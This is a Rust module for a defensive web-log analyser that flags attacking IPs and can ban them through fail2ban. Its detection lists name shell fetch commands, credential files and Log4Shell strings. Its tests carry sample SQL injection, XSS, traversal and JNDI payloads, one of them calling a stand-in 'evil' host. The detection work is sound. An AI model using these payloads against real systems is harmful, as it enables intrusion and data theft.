//! Attacks on a website, read from an nginx or Apache access log in the
//! common or combined format. Per source IP it counts:
//!
//! - attack requests: SQL injection, XSS, path traversal, command/code
//!   injection (incl. Log4Shell), probes for secrets (`/.env`, `/.git/`, …)
//!   and known scanner user agents;
//! - login attempts: POSTs to a login path (brute force, credential stuffing);
//! - error responses: 400/404 bursts from content discovery.
//!
//! Reports by default; `--enforce` bans through fail2ban, `--follow` reacts
//! live. Matching is on the URL-decoded, lower-cased request line, so it
//! catches common payloads, not every obfuscation: put a WAF in front for
//! that (see the README).

use std::collections::BTreeMap;
use std::fs;
use std::net::IpAddr;
use std::path::Path;
use std::time::Duration;

use anyhow::{Context, Result};
use serde::Serialize;

use crate::{enforce, follow};

#[derive(Debug, PartialEq)]
pub struct Req {
    pub ip: IpAddr,
    pub method: String,
    pub target: String,
    pub status: u16,
    pub ua: String,
}

/// One access-log line in common/combined format.
pub fn parse_line(line: &str) -> Option<Req> {
    let ip: IpAddr = line.split_whitespace().next()?.parse().ok()?;
    let q1 = line.find('"')?;
    // The request may contain escaped quotes; it ends at `" <status> `.
    let after_q1 = &line[q1 + 1..];
    let mut end = None;
    for (i, _) in after_q1.match_indices("\" ") {
        let rest = &after_q1[i + 2..];
        let code = rest.split_whitespace().next().unwrap_or("");
        if code.len() == 3 && code.bytes().all(|b| b.is_ascii_digit()) {
            end = Some(i);
            break;
        }
    }
    let end = end?;
    let request = &after_q1[..end];
    let rest = &after_q1[end + 2..];
    let status: u16 = rest.split_whitespace().next()?.parse().ok()?;
    let mut parts = request.splitn(3, ' ');
    let method = parts.next().unwrap_or("").to_string();
    let target = parts.next().unwrap_or("").to_string();
    // User agent: the last quoted field, if the line has one after status.
    let ua = rest
        .rsplit_once('"')
        .and_then(|(head, _)| head.rsplit_once('"'))
        .map(|(_, ua)| ua.to_string())
        .unwrap_or_default();
    Some(Req {
        ip,
        method,
        target,
        status,
        ua,
    })
}

fn hex(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn percent_decode(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        match b[i] {
            b'%' if i + 2 < b.len() => {
                if let (Some(h), Some(l)) = (hex(b[i + 1]), hex(b[i + 2])) {
                    out.push(h << 4 | l);
                    i += 3;
                    continue;
                }
                out.push(b'%');
            }
            b'+' => out.push(b' '),
            // nginx escapes bytes in the log as \xHH.
            b'\\' if i + 3 < b.len() && b[i + 1] == b'x' => {
                if let (Some(h), Some(l)) = (hex(b[i + 2]), hex(b[i + 3])) {
                    out.push(h << 4 | l);
                    i += 4;
                    continue;
                }
                out.push(b'\\');
            }
            c => out.push(c),
        }
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Decoded twice (double encoding), lower-cased, SQL comments as spaces,
/// whitespace collapsed.
fn normalize(target: &str) -> String {
    let once = percent_decode(target);
    let twice = percent_decode(&once);
    let lower = twice.to_lowercase().replace("/**/", " ");
    lower.split_whitespace().collect::<Vec<_>>().join(" ")
}

const SQLI: &[&str] = &[
    "union select",
    "union all select",
    "' or '1'='1",
    "' or 1=1",
    "\" or 1=1",
    "or 1=1--",
    "' and 1=1",
    "sleep(",
    "pg_sleep(",
    "benchmark(",
    "waitfor delay",
    "information_schema",
    "load_file(",
    "into outfile",
    "xp_cmdshell",
    "extractvalue(",
    "updatexml(",
    "@@version",
];
const XSS: &[&str] = &[
    "<script",
    "javascript:",
    "onerror=",
    "onload=",
    "<svg",
    "<iframe",
    "alert(",
    "document.cookie",
];
const TRAVERSAL: &[&str] = &[
    "../",
    "..\\",
    "/etc/passwd",
    "/etc/shadow",
    "/proc/self/",
    "c:\\windows",
    "win.ini",
    "boot.ini",
];
const INJECTION: &[&str] = &[
    "${jndi:",
    "${env:",
    ";wget ",
    ";curl ",
    "|wget ",
    "|curl ",
    "$(",
    "/bin/sh",
    "/bin/bash",
    "cmd.exe",
    "powershell",
    "<?php",
    "base64_decode(",
    "phpinfo(",
    "eval(",
    "() {",
];
/// Paths a normal visitor never asks for.
const PROBE: &[&str] = &[
    "/.env",
    "/.git/",
    "/.git/config",
    "/.svn/",
    "/.hg/",
    "/.aws/",
    "/.ssh/",
    "/.docker",
    "/.vscode/",
    "/.ds_store",
    "/.htpasswd",
    "/.htaccess",
    "/id_rsa",
    "/wp-config.php",
    "/config.php.bak",
    "/phpmyadmin",
    "/pma/",
    "/adminer",
    "/server-status",
    "/actuator/",
    "/vendor/phpunit",
    "/cgi-bin/",
    "/boaform",
    "/hnap1",
    "/backup.zip",
    "/backup.sql",
    "/dump.sql",
    "/database.sql",
];
const SCANNERS: &[&str] = &[
    "sqlmap",
    "nikto",
    "nuclei",
    "masscan",
    "zgrab",
    "gobuster",
    "dirbuster",
    "wpscan",
    "nmap",
    "acunetix",
    "nessus",
    "openvas",
    "wfuzz",
    "ffuf",
    "feroxbuster",
    "jaeles",
];

pub const DEFAULT_LOGIN_PATHS: &[&str] = &[
    "/login",
    "/signin",
    "/sign-in",
    "/wp-login.php",
    "/xmlrpc.php",
    "/user/login",
    "/admin/login",
    "/api/login",
    "/auth/login",
    "/account/login",
];

/// What one request looks like. Several kinds can match one request; the
/// first attack kind is reported.
#[derive(Debug, PartialEq, Eq, Clone, Copy)]
pub enum Kind {
    Sqli,
    Xss,
    Traversal,
    Injection,
    Probe,
    Scanner,
    Login,
    Error,
}

impl Kind {
    fn name(self) -> &'static str {
        match self {
            Kind::Sqli => "sqli",
            Kind::Xss => "xss",
            Kind::Traversal => "traversal",
            Kind::Injection => "injection",
            Kind::Probe => "probe",
            Kind::Scanner => "scanner",
            Kind::Login => "login",
            Kind::Error => "error",
        }
    }

    /// The counter a kind adds to.
    fn bucket(self) -> &'static str {
        match self {
            Kind::Login => "login",
            Kind::Error => "error",
            _ => "attack",
        }
    }
}

fn any(hay: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| hay.contains(n))
}

pub fn classify(r: &Req, login_paths: &[String]) -> Vec<Kind> {
    let mut kinds = Vec::new();
    let t = normalize(&r.target);
    let path = t.split(['?', '#']).next().unwrap_or("");
    let ua = r.ua.to_lowercase();
    if any(&t, SQLI) {
        kinds.push(Kind::Sqli);
    }
    if any(&t, XSS) {
        kinds.push(Kind::Xss);
    }
    if any(&t, TRAVERSAL) {
        kinds.push(Kind::Traversal);
    }
    if any(&t, INJECTION) || any(&ua, &["${jndi:", "() {"]) {
        kinds.push(Kind::Injection);
    }
    if PROBE
        .iter()
        .any(|p| path.starts_with(p) || path.ends_with(p.trim_end_matches('/')))
    {
        kinds.push(Kind::Probe);
    }
    if any(&ua, SCANNERS) {
        kinds.push(Kind::Scanner);
    }
    if r.method.eq_ignore_ascii_case("POST")
        && login_paths
            .iter()
            .any(|l| path.trim_end_matches('/') == l.trim_end_matches('/'))
    {
        kinds.push(Kind::Login);
    }
    if matches!(r.status, 400 | 404) {
        kinds.push(Kind::Error);
    }
    kinds
}

#[derive(Debug, Clone, Copy)]
pub struct Thresholds {
    pub attack: usize,
    pub login: usize,
    pub error: usize,
}

impl Thresholds {
    fn of(&self, bucket: &str) -> usize {
        match bucket {
            "login" => self.login,
            "error" => self.error,
            _ => self.attack,
        }
        .max(1)
    }
}

const SECRET_PARAMS: &[&str] = &[
    "token", "key", "pass", "secret", "auth", "session", "sig", "code", "jwt",
];

/// A request target safe to print: values of secret-looking query
/// parameters masked, at most 120 characters.
/// The query part names a secret, also when its key, `=` or `&` is
/// percent-encoded (`t%6Fken=…`, `a=1%26token=…`): decoded until it stops
/// changing, as a reader of the sample would decode it.
fn secret_param(kv: &str) -> bool {
    let mut d = kv.to_string();
    for _ in 0..4 {
        let next = percent_decode(&d);
        if next == d {
            break;
        }
        d = next;
    }
    d.split('&').any(|part| {
        let k = part.split('=').next().unwrap_or("").to_lowercase();
        part.contains('=') && SECRET_PARAMS.iter().any(|s| k.contains(s))
    })
}

fn sample(target: &str) -> String {
    let masked = match target.split_once('?') {
        None => target.to_string(),
        Some((path, query)) => {
            let q: Vec<String> = query
                .split('&')
                .map(|kv| {
                    if !secret_param(kv) {
                        kv.to_string()
                    } else if let Some((k, _)) = kv.split_once('=') {
                        format!("{k}=***")
                    } else {
                        "***".to_string()
                    }
                })
                .collect();
            format!("{path}?{}", q.join("&"))
        }
    };
    if masked.chars().count() > 120 {
        format!("{}…", masked.chars().take(119).collect::<String>())
    } else {
        masked
    }
}

#[derive(Serialize, Debug, Default)]
pub struct Offender {
    pub ip: String,
    pub requests: usize,
    pub attack: usize,
    pub login: usize,
    pub error: usize,
    /// Count per kind, e.g. {"sqli": 4, "probe": 2}.
    pub kinds: BTreeMap<&'static str, usize>,
    /// Up to 3 attack requests, secrets masked.
    pub samples: Vec<String>,
}

impl Offender {
    fn reason(&self) -> String {
        let kinds: Vec<String> = self.kinds.iter().map(|(k, n)| format!("{k} {n}")).collect();
        kinds.join(", ")
    }
}

/// IPs over any threshold in a whole log, worst first.
pub fn offenders(log: &str, t: Thresholds, login_paths: &[String]) -> Vec<Offender> {
    let mut by_ip: BTreeMap<IpAddr, Offender> = BTreeMap::new();
    for line in log.lines() {
        let Some(r) = parse_line(line) else { continue };
        let o = by_ip.entry(r.ip).or_default();
        o.requests += 1;
        let kinds = classify(&r, login_paths);
        let mut is_attack = false;
        for k in &kinds {
            *o.kinds.entry(k.name()).or_default() += 1;
            match k.bucket() {
                "login" => o.login += 1,
                "error" => o.error += 1,
                _ => is_attack = true,
            }
        }
        if is_attack {
            o.attack += 1;
            let smp = sample(&r.target);
            if o.samples.len() < 3 && !o.samples.contains(&smp) {
                o.samples.push(smp);
            }
        }
    }
    let mut out: Vec<Offender> = by_ip
        .into_iter()
        .filter(|(_, o)| {
            o.attack >= t.of("attack") || o.login >= t.of("login") || o.error >= t.of("error")
        })
        .map(|(ip, mut o)| {
            o.ip = ip.to_string();
            o
        })
        .collect();
    out.sort_by(|a, b| {
        (b.attack, b.login, b.error)
            .cmp(&(a.attack, a.login, a.error))
            .then(a.ip.cmp(&b.ip))
    });
    out
}

pub fn run(
    log: &Path,
    t: Thresholds,
    login_paths: &[String],
    json: bool,
    jail: &str,
    opts: &enforce::Opts,
) -> Result<u8> {
    let bytes = fs::read(log).with_context(|| format!("reading {}", log.display()))?;
    let text = String::from_utf8_lossy(&bytes);
    let found = offenders(&text, t, login_paths);
    if json {
        println!("{}", serde_json::to_string_pretty(&found)?);
    } else if found.is_empty() {
        println!("no attacking IP found in {}", log.display());
    } else {
        for o in &found {
            println!("{:<40} {:>6} requests  {}", o.ip, o.requests, o.reason());
            for s in &o.samples {
                println!("    {s}");
            }
        }
        if !opts.enforce {
            println!(
                "\nTo ban through fail2ban: rerun with --enforce (try --dry-run first), or e.g.:"
            );
            for o in found.iter().take(5) {
                println!("  sudo redguard ban --jail {jail} {}", o.ip);
            }
        }
    }
    let mut code = u8::from(!found.is_empty());
    if opts.enforce && !found.is_empty() {
        let list: Vec<(String, String)> = found
            .iter()
            .map(|o| (o.ip.clone(), format!("web: {}", o.reason())))
            .collect();
        code = code.max(enforce::ban_ips(&list, jail, opts, &mut enforce::System)?);
    }
    Ok(code)
}

/// Live mode: act on an IP the moment one of its counters reaches its
/// threshold within `window`.
pub fn follow(
    log: &Path,
    t: Thresholds,
    login_paths: &[String],
    window: Duration,
    json: bool,
    jail: &str,
    opts: &enforce::Opts,
) -> Result<u8> {
    if opts.enforce {
        enforce::preflight(opts)?;
    }
    let mut w = follow::Window::new(window);
    let secs = window.as_secs();
    follow::run(log, |line, now| {
        let Some(r) = parse_line(line) else {
            return Ok(());
        };
        let kinds = classify(&r, login_paths);
        // One hit per bucket per request, named by its first kind.
        let mut done: Vec<&str> = Vec::new();
        for k in kinds {
            let bucket = k.bucket();
            if done.contains(&bucket) {
                continue;
            }
            done.push(bucket);
            let n = w.hit(r.ip, bucket, now);
            if n >= t.of(bucket) && w.first_action(r.ip, now) {
                let reason = format!(
                    "web: {n} {bucket} requests in {secs}s (last: {} {})",
                    k.name(),
                    sample(&r.target)
                );
                follow::alert(r.ip, &reason, json, jail, opts)?;
                break;
            }
        }
        Ok(())
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn line(ip: &str, req: &str, status: u16, ua: &str) -> String {
        format!("{ip} - - [08/Dec/2026:01:00:00 +0000] \"{req}\" {status} 512 \"-\" \"{ua}\"")
    }

    fn logins() -> Vec<String> {
        DEFAULT_LOGIN_PATHS.iter().map(|s| s.to_string()).collect()
    }

    fn kinds(req: &str, status: u16, ua: &str) -> Vec<Kind> {
        let l = line("203.0.113.9", req, status, ua);
        classify(&parse_line(&l).unwrap(), &logins())
    }

    #[test]
    fn parses_combined_and_common() {
        let r = parse_line(&line(
            "2001:db8::1",
            "GET /a?b=\\\"c HTTP/1.1",
            200,
            "Mozilla/5.0",
        ))
        .unwrap();
        assert_eq!(r.ip, "2001:db8::1".parse::<IpAddr>().unwrap());
        assert_eq!(r.method, "GET");
        assert_eq!(r.target, "/a?b=\\\"c");
        assert_eq!(r.status, 200);
        assert_eq!(r.ua, "Mozilla/5.0");
        let common = "198.51.100.4 - - [08/Dec/2026:01:00:00 +0000] \"GET / HTTP/1.0\" 404 0";
        let r = parse_line(common).unwrap();
        assert_eq!((r.status, r.ua.as_str()), (404, ""));
        assert!(parse_line("not a log line").is_none());
        assert!(
            parse_line("1.2.3.4 - - [x] \"\\x16\\x03\\x01\" 400 0 \"-\" \"-\"").is_some(),
            "binary junk still counted"
        );
    }

    #[test]
    fn detects_attacks() {
        assert_eq!(
            kinds(
                "GET /item?id=1%27%20UNION%20SELECT%20pass HTTP/1.1",
                200,
                "x"
            ),
            vec![Kind::Sqli]
        );
        assert_eq!(
            kinds("GET /q?id=1%2527/**/or/**/1=1-- HTTP/1.1", 200, "x"),
            vec![Kind::Sqli],
            "double-encoded, comment-split"
        );
        assert_eq!(
            kinds(
                "GET /s?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1",
                200,
                "x"
            ),
            vec![Kind::Xss]
        );
        assert_eq!(
            kinds("GET /dl?f=..%2F..%2Fetc%2Fpasswd HTTP/1.1", 200, "x"),
            vec![Kind::Traversal]
        );
        assert_eq!(
            kinds("GET / HTTP/1.1", 200, "${jndi:ldap://evil/a}"),
            vec![Kind::Injection],
            "Log4Shell in the user agent"
        );
        assert_eq!(
            kinds("GET /.env HTTP/1.1", 404, "x"),
            vec![Kind::Probe, Kind::Error]
        );
        assert_eq!(
            kinds("GET /app/.git/config HTTP/1.1", 403, "x"),
            vec![Kind::Probe]
        );
        assert_eq!(
            kinds("GET / HTTP/1.1", 200, "sqlmap/1.8"),
            vec![Kind::Scanner]
        );
        assert_eq!(
            kinds("POST /wp-login.php HTTP/1.1", 200, "x"),
            vec![Kind::Login]
        );
        assert_eq!(
            kinds("GET /login HTTP/1.1", 200, "x"),
            vec![],
            "GET is not an attempt"
        );
    }

    #[test]
    fn ignores_normal_traffic() {
        for req in [
            "GET / HTTP/1.1",
            "GET /blog/2026/12/union-station-review HTTP/1.1",
            "GET /search?q=select+a+union+rep HTTP/1.1",
            "GET /static/app.js?v=3 HTTP/1.1",
            "POST /api/orders HTTP/1.1",
            "GET /env/settings HTTP/1.1",
        ] {
            assert_eq!(kinds(req, 200, "Mozilla/5.0"), vec![], "{req}");
        }
    }

    #[test]
    fn masks_secrets_in_samples() {
        assert_eq!(
            sample("/cb?api_key=sk_live_abcdef&q=1' or 1=1"),
            "/cb?api_key=***&q=1' or 1=1"
        );
        assert!(sample(&"/a".repeat(200)).chars().count() <= 120);
        // Encoded keys, `=` and `&` don't hide a secret.
        for t in [
            "/r?t%6Fken=s3cr3tvalue&x=../",
            "/r?t%25256Fken=s3cr3tvalue",
            "/r?token%3Ds3cr3tvalue",
            "/r?a=1%26password%3Ds3cr3tvalue",
        ] {
            assert!(!sample(t).contains("s3cr3t"), "{t} -> {}", sample(t));
        }
        assert_eq!(sample("/r?q=1&page=2"), "/r?q=1&page=2");
    }

    #[test]
    fn thresholds_per_bucket() {
        let mut log = String::new();
        for _ in 0..3 {
            log += &line(
                "203.0.113.9",
                "GET /?id=1%27%20or%201=1-- HTTP/1.1",
                200,
                "x",
            );
            log += "\n";
        }
        for _ in 0..12 {
            log += &line("198.51.100.4", "POST /login HTTP/1.1", 401, "x");
            log += "\n";
        }
        for i in 0..5 {
            log += &line("192.0.2.7", &format!("GET /p{i} HTTP/1.1"), 404, "x");
            log += "\n";
        }
        log += &line("192.0.2.8", "GET / HTTP/1.1", 200, "Mozilla");
        let t = Thresholds {
            attack: 3,
            login: 10,
            error: 50,
        };
        let o = offenders(&log, t, &logins());
        let ips: Vec<&str> = o.iter().map(|o| o.ip.as_str()).collect();
        assert_eq!(ips, vec!["203.0.113.9", "198.51.100.4"]);
        assert_eq!(o[0].kinds["sqli"], 3);
        assert_eq!(o[1].login, 12);
        let t = Thresholds { error: 5, ..t };
        assert_eq!(offenders(&log, t, &logins()).len(), 3);
    }
}
